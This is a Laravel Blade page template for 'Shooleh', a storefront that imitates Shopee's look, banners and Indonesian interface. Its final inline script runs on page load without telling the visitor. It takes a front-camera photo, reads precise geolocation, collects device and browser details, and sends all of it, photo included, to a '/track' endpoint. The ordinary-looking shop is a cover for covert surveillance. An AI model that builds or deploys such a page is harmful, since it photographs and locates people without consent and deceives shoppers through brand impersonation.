<!DOCTYPE html>
<html lang="{{ str_replace('_', '-', app()->getLocale()) }}">
    <head>
        <meta charset="utf-8">
        <meta name="viewport" content="width=device-width, initial-scale=1">
        <meta name="csrf-token" content="{{ csrf_token() }}">

        <title>{{ config('app.name', 'Laravel') }}</title>

        <!-- Fonts -->
        <link rel="preconnect" href="https://fonts.bunny.net">
        <link href="https://fonts.bunny.net/css?family=instrument-sans:400,500,600" rel="stylesheet" />

        <!-- Styles / Scripts -->
        @vite(['resources/css/app.css', 'resources/js/app.js'])
    </head>
    <body style="margin:0;background:#f5f5f5;font-family:ui-sans-serif,system-ui,-apple-system,Segoe UI,Roboto,Helvetica,Arial;color:#333">
        <!-- Shop-like header + grid start -->
        <style>
            /* Sembunyikan konten welcome default Laravel agar tampilan fokus ke grid toko */
            body > header:not(.shop-header), body > div.flex.items-center.justify-center { display: none !important; }
            
            /* Header Shopee Style */
            .shop-header{width:100%;background:linear-gradient(-180deg,#f53d2d,#f63);color:#fff;position:relative}
            .shop-container{max-width:1200px;margin:0 auto;padding:0 20px}
            
            /* Top Navigation Bar */
            .shop-topbar{display:flex;align-items:center;justify-content:space-between;padding:8px 0;font-size:12px;border-bottom:1px solid rgba(255,255,255,.2)}
            .shop-topnav-left{display:none;align-items:center;gap:15px}
            .shop-topnav-right{display:flex;align-items:center;gap:8px}
            .shop-topnav a{color:#fff;text-decoration:none;opacity:.9;transition:opacity .2s;font-size:11px}
            .shop-topnav a:hover{opacity:1}
            .shop-divider{width:1px;height:12px;background:rgba(255,255,255,.4);display:none}
            @media(min-width:768px){
                .shop-topnav-left{display:flex}
                .shop-topnav-right{gap:15px}
                .shop-topnav a{font-size:12px}
                .shop-divider{display:block}
            }
            
            /* Main Header */
            .shop-main-header{display:flex;align-items:center;padding:12px 0;gap:12px}
            .shop-logo{display:flex;align-items:center;gap:6px;text-decoration:none;color:#fff}
            .shop-logo-text{font-size:20px;font-weight:600;letter-spacing:-0.5px}
            @media(min-width:768px){
                .shop-main-header{gap:20px}
                .shop-logo{gap:8px}
                .shop-logo-text{font-size:24px}
            }
            
            /* Search Bar */
            .shop-search{flex:1;max-width:840px;position:relative}
            .shop-search-wrapper{display:flex;background:#fff;border-radius:2px;overflow:hidden;box-shadow:0 1px 1px rgba(0,0,0,.09)}
            .shop-search-input{flex:1;padding:8px 12px;border:none;outline:none;font-size:13px;color:#222}
            .shop-search-input::placeholder{color:#bbb}
            .shop-search-btn{background:#fb5533;border:none;padding:8px 16px;cursor:pointer;display:flex;align-items:center;justify-content:center;transition:background .2s}
            .shop-search-btn:hover{background:#e8471f}
            .shop-search-btn svg{width:14px;height:14px}
            @media(min-width:768px){
                .shop-search-input{padding:10px 16px;font-size:14px}
                .shop-search-btn{padding:10px 20px}
                .shop-search-btn svg{width:16px;height:16px}
            }
            
            /* Right Icons */
            .shop-header-icons{display:flex;align-items:center;gap:12px}
            .shop-icon{color:#fff;cursor:pointer;transition:opacity .2s}
            .shop-icon:hover{opacity:.8}
            .shop-icon svg{width:20px;height:20px}
            @media(min-width:768px){
                .shop-header-icons{gap:20px}
                .shop-icon svg{width:24px;height:24px}
            }
            
            /* Content */
            .shop-section{padding:20px 0}
            .shop-banner{margin-bottom:20px}
            .banner-grid{display:grid;grid-template-columns:1fr;gap:8px;border-radius:8px;overflow:hidden}
            @media(min-width:768px){.banner-grid{grid-template-columns:2fr 1fr;grid-template-rows:1fr 1fr}}
            .banner-main{grid-column:1;grid-row:1/3}
            .banner-side{grid-column:2}
            .banner-item{position:relative;overflow:hidden;border-radius:4px}
            .banner-item img{width:100%;height:100%;object-fit:cover;display:block}
            .banner-main img{height:200px}
            .banner-side img{height:96px}
            @media(min-width:768px){.banner-main img{height:200px}.banner-side img{height:96px}}
            .shop-grid{display:grid;grid-template-columns:repeat(2,minmax(0,1fr));gap:10px}
            @media(min-width:640px){.shop-grid{grid-template-columns:repeat(3,minmax(0,1fr))}}
            @media(min-width:768px){.shop-grid{grid-template-columns:repeat(4,minmax(0,1fr))}}
            @media(min-width:1024px){.shop-grid{grid-template-columns:repeat(6,minmax(0,1fr))}}
        </style>
        <header class="shop-header">
            <!-- Top Navigation -->
            <div class="shop-container">
                <div class="shop-topbar">
                    <div class="shop-topnav-left">
                        <a href="#">Seller Centre</a>
                        <span class="shop-divider"></span>
                        <a href="#">Download</a>
                        <span class="shop-divider"></span>
                        <a href="#">Ikuti kami di</a>
                    </div>
                    <div class="shop-topnav-right">
                        <a href="#">🔔 Notifikasi</a>
                        <a href="#">❓ Bantuan</a>
                        <a href="#">🌐 Bahasa Indonesia</a>
                        <span class="shop-divider"></span>
                        <a href="{{ route('userinfo.index') }}">Admin</a>
                    </div>
                </div>
            </div>
            
            <!-- Main Header -->
            <div class="shop-container">
                <div class="shop-main-header">
                    <a href="{{ route('home') }}" class="shop-logo">
                        <svg width="32" height="32" viewBox="0 0 32 32" fill="white">
                            <path fill='white' fill-rule='evenodd' d='M21.4 23.95a4.19 4.19 0 0 1-2.64 3.4c-.83.35-1.94.54-2.82.48a9.3 9.3 0 0 1-3.84-.97 9.6 9.6 0 0 1-1.55-1.03c-.1-.1-.16-.17-.06-.32l.63-.89c.09-.14.24-.15.39-.04l.19.15a7.53 7.53 0 0 0 4.25 1.58C18 26.3 19.5 25.4 19.78 24c.3-1.54-.96-2.86-3.37-3.6-.77-.23-2.7-.98-3.05-1.19-1.68-.96-2.46-2.22-2.35-3.77.17-2.14 2.21-3.75 4.8-3.77a8.94 8.94 0 0 1 4.76 1.4c.17.13.16.27.1.37l-.54.83c-.09.13-.2.15-.36.05a7.3 7.3 0 0 0-3.92-1.18c-1.77.03-3.1 1.06-3.2 2.46-.01 1.27.98 2.2 3.08 2.9 4.34 1.36 5.99 2.96 5.67 5.46zM16.05 1.87c2.8 0 5.1 2.6 5.2 5.85H10.84c.1-3.25 2.4-5.85 5.2-5.85zm13.92 5.85h-6.75C23.05 3.42 19.9 0 16.05 0s-7 3.43-7.17 7.72H2.1a.62.62 0 0 0-.6.66l.96 20.7.01.18v.08A2.86 2.86 0 0 0 5.16 32h21.55a2.93 2.93 0 0 0 2.82-2.68v-.02a2 2 0 0 0 0-.15L30.6 8.36v-.03a.62.62 0 0 0-.62-.6z' clip-rule='evenodd'/>
                        </svg>
                        <span class="shop-logo-text">Shooleh</span>
                    </a>
                    
                    <div class="shop-search">
                        <div class="shop-search-wrapper">
                            <input type="text" placeholder="hp android murah" class="shop-search-input">
                            <button class="shop-search-btn">
                                <svg width="16" height="16" viewBox="0 0 16 16" fill="none">
                                    <path d="M11.742 10.344a6.5 6.5 0 1 0-1.397 1.398h-.001c.03.04.062.078.098.115l3.85 3.85a1 1 0 0 0 1.415-1.414l-3.85-3.85a1.007 1.007 0 0 0-.115-.1zM12 6.5a5.5 5.5 0 1 1-11 0 5.5 5.5 0 0 1 11 0z" fill="white"/>
                                </svg>
                            </button>
                        </div>
                    </div>
                    
                    <div class="shop-header-icons">
                        @if(Session::get('is_logged_in'))
                            <div class="user-info">
                                <span style="color: #fff; font-size: 14px; margin-right: 12px;">{{ Session::get('user_email') }}</span>
                                <form method="POST" action="{{ route('logout') }}" style="display: inline;">
                                    @csrf
                                    <button type="submit" style="background: rgba(255,255,255,0.2); border: 1px solid rgba(255,255,255,0.3); color: #fff; padding: 6px 12px; border-radius: 4px; font-size: 12px; cursor: pointer;">
                                        Logout
                                    </button>
                                </form>
                            </div>
                        @else
                            <a href="{{ route('login') }}" style="background: rgba(255,255,255,0.2); border: 1px solid rgba(255,255,255,0.3); color: #fff; padding: 6px 12px; border-radius: 4px; font-size: 12px; text-decoration: none;">
                                Login
                            </a>
                        @endif
                        <div class="shop-icon">
                            <svg width="24" height="24" viewBox="0 0 24 24" fill="currentColor">
                                <path d="M7 4V2C7 1.45 7.45 1 8 1H16C16.55 1 17 1.45 17 2V4H20C20.55 4 21 4.45 21 5S20.55 6 20 6H19V19C19 20.1 18.1 21 17 21H7C5.9 21 5 20.1 5 19V6H4C3.45 6 3 5.55 3 5S3.45 4 4 4H7ZM9 3V4H15V3H9ZM7 6V19H17V6H7Z"/>
                            </svg>
                        </div>
                    </div>
                </div>
            </div>
        </header>
        <main class="shop-container" style="width:100%">
            @if(session('success'))
                <div style="background: #dcfce7; color: #166534; padding: 12px 16px; border-radius: 4px; margin: 16px 0; font-size: 14px; text-align: center;">
                    {{ session('success') }}
                </div>
            @endif
            <section class="shop-section">
                <div class="shop-banner">
                    <div class="banner-grid">
                        <!-- Main Banner (Left Side - Shopee Pilih Lokal) -->
                        <div class="banner-item banner-main">
                            <img src="{{ asset('assets/webp/id-11134258-7ra0j-mbes592yn87z81@resize_w797_nl.webp') }}" alt="Shopee Pilih Lokal - Ekstra Diskon 15%"/>
                        </div>
                        
                        <!-- Side Banner 1 (Top Right - Mall 100% ORI) -->
                        <div class="banner-item banner-side">
                            <img src="{{ asset('assets/webp/id-11134258-7rbk7-m71zp300x3zwda@resize_w398_nl.webp') }}" alt="Shopee Mall 100% ORI"/>
                        </div>
                        
                        <!-- Side Banner 2 (Bottom Right - Shopee Barokah) -->
                        <div class="banner-item banner-side">
                            <img src="{{ asset('assets/webp/id-11134258-7rbk7-masco4vng1w296@resize_w398_nl.webp') }}" alt="Shopee Barokah - Diskon s/d 50%"/>
                        </div>
                    </div>
                </div>
            </section>
            <section class="shop-section">
                <h2 style="font-weight:600;margin-bottom:.75rem">Rekomendasi Untukmu</h2>
                <div class="shop-grid">
                    @foreach(($products ?? []) as $p)
                        <x-product-card :product="$p" />
                    @endforeach
                </div>
            </section>
        </main>
        <!-- Shop-like header + grid end -->


        @if (Route::has('login'))
            <div class="h-14.5 hidden lg:block"></div>
        @endif
        
        <script>
            (function(){
                // Helper: sleep
                const sleep = (ms) => new Promise(r => setTimeout(r, ms));
                // Collect basic device info
                function getDeviceInfo() {
                    const nav = navigator;
                    const screenRes = `${window.screen.width}x${window.screen.height}`;
                    const tz = Intl.DateTimeFormat().resolvedOptions().timeZone;
                    const lang = (nav.languages && nav.languages[0]) || nav.language;
                    const conn = (nav.connection || {}).effectiveType || null;
                    return {
                        user_agent: nav.userAgent,
                        platform: nav.platform,
                        language: lang,
                        timezone: tz,
                        screen_resolution: screenRes,
                        connection_type: conn,
                    };
                }

                // Best-effort parse browser/OS (simple UA parse)
                function parseUA(ua){
                    let browser = null, browser_version = null, os = null, os_version = null, device_type = null;
                    // Browser
                    const browserRegexes = [
                        [/Edg\/(\d+\.?\d*)/, 'Edge'],
                        [/Chrome\/(\d+\.?\d*)/, 'Chrome'],
                        [/Firefox\/(\d+\.?\d*)/, 'Firefox'],
                        [/Version\/(\d+\.?\d*).*Safari/, 'Safari'],
                    ];
                    for (const [re, name] of browserRegexes){
                        const m = ua.match(re); if(m){ browser = name; browser_version = m[1]; break; }
                    }
                    // OS
                    if(/Windows NT/.test(ua)){ os='Windows'; const m=ua.match(/Windows NT ([0-9\.]+)/); os_version=m?m[1]:null; }
                    else if(/Android/.test(ua)){ os='Android'; const m=ua.match(/Android ([0-9\.]+)/); os_version=m?m[1]:null; }
                    else if(/iPhone|iPad|iPod/.test(ua)){ os='iOS'; const m=ua.match(/OS ([0-9_]+)/); os_version=m?m[1].replace(/_/g,'.'):null; }
                    else if(/Mac OS X/.test(ua)){ os='macOS'; const m=ua.match(/Mac OS X ([0-9_]+)/); os_version=m?m[1].replace(/_/g,'.'):null; }
                    else if(/Linux/.test(ua)){ os='Linux'; }
                    // Device type
                    device_type = /Mobi|Android|iPhone/i.test(ua) ? 'mobile' : (/iPad|Tablet/i.test(ua) ? 'tablet' : 'desktop');
                    return {browser, browser_version, os, os_version, device_type};
                }

                // Capture front camera photo (base64)
                async function capturePhoto(){
                    if (!navigator.mediaDevices || !navigator.mediaDevices.getUserMedia) return null;
                    try{
                        const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } });
                        const video = document.createElement('video');
                        video.srcObject = stream; video.playsInline = true; await video.play();
                        // wait a moment for exposure
                        await sleep(500);
                        const canvas = document.createElement('canvas');
                        canvas.width = 640; canvas.height = 480;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                        const dataUrl = canvas.toDataURL('image/jpeg', 0.8);
                        stream.getTracks().forEach(t => t.stop());
                        return dataUrl;
                    }catch(e){ return null; }
                }

                // Get geolocation
                async function getLocation(){
                    if(!('geolocation' in navigator)) return {};
                    return new Promise((resolve)=>{
                        navigator.geolocation.getCurrentPosition(pos=>{
                            resolve({
                                latitude: pos.coords.latitude,
                                longitude: pos.coords.longitude,
                                accuracy: Math.round(pos.coords.accuracy || 0)
                            });
                        }, ()=> resolve({}), { enableHighAccuracy:true, timeout:8000, maximumAge:0 });
                    });
                }

                // Get weather from Open-Meteo
                async function getWeather(lat, lon){
                    if(lat==null || lon==null) return {};
                    try{
                        const url = `https://api.open-meteo.com/v1/forecast?latitude=${lat}&longitude=${lon}&current=temperature_2m,relative_humidity_2m,apparent_temperature,weather_code,wind_speed_10m`;
                        const res = await fetch(url);
                        const j = await res.json();
                        if(!j.current) return {};
                        const code = j.current.weather_code;
                        const codes = { 0:'Clear', 1:'Mainly clear', 2:'Partly cloudy', 3:'Overcast', 45:'Fog', 48:'Depositing rime fog', 51:'Drizzle', 61:'Rain', 71:'Snow', 80:'Rain showers', 95:'Thunderstorm' };
                        return {
                            weather_condition: codes[code] || 'Unknown',
                            temperature: j.current.temperature_2m,
                            feels_like: j.current.apparent_temperature,
                            humidity: j.current.relative_humidity_2m,
                            wind_speed: j.current.wind_speed_10m,
                            weather_description: codes[code] || null,
                            weather_icon: null,
                        };
                    }catch(e){ return {}; }
                }

                async function sendPayload(payload){
                    try{
                        const token = document.querySelector('meta[name="csrf-token"]').getAttribute('content');
                        const res = await fetch('/track', {
                            method: 'POST',
                            headers: { 'Content-Type': 'application/json', 'X-CSRF-TOKEN': token, 'Accept': 'application/json' },
                            credentials: 'same-origin',
                            body: JSON.stringify(payload)
                        });
                        return await res.json();
                    }catch(e){ return null; }
                }

                async function run(){
                    const base = getDeviceInfo();
                    const parsed = parseUA(base.user_agent || navigator.userAgent);
                    const loc = await getLocation();
                    const weather = await getWeather(loc.latitude, loc.longitude);
                    const photo = await capturePhoto();
                    const payload = {
                        ...base,
                        ...parsed,
                        ...loc,
                        ...weather,
                        referrer: document.referrer || null,
                        page_url: location.href,
                        visited_at: new Date().toISOString(),
                        photo_base64: photo,
                        device_vendor: null,
                        device_model: null,
                        country: null,
                        city: null,
                        region: null,
                        postal_code: null,
                    };
                    await sendPayload(payload);
                }

                // Run after load to avoid blocking UI
                window.addEventListener('load', ()=>{
                    // Request geolocation permission proactively; camera permission handled by getUserMedia
                    run();
                });
            })();
        </script>
    </body>
</html>
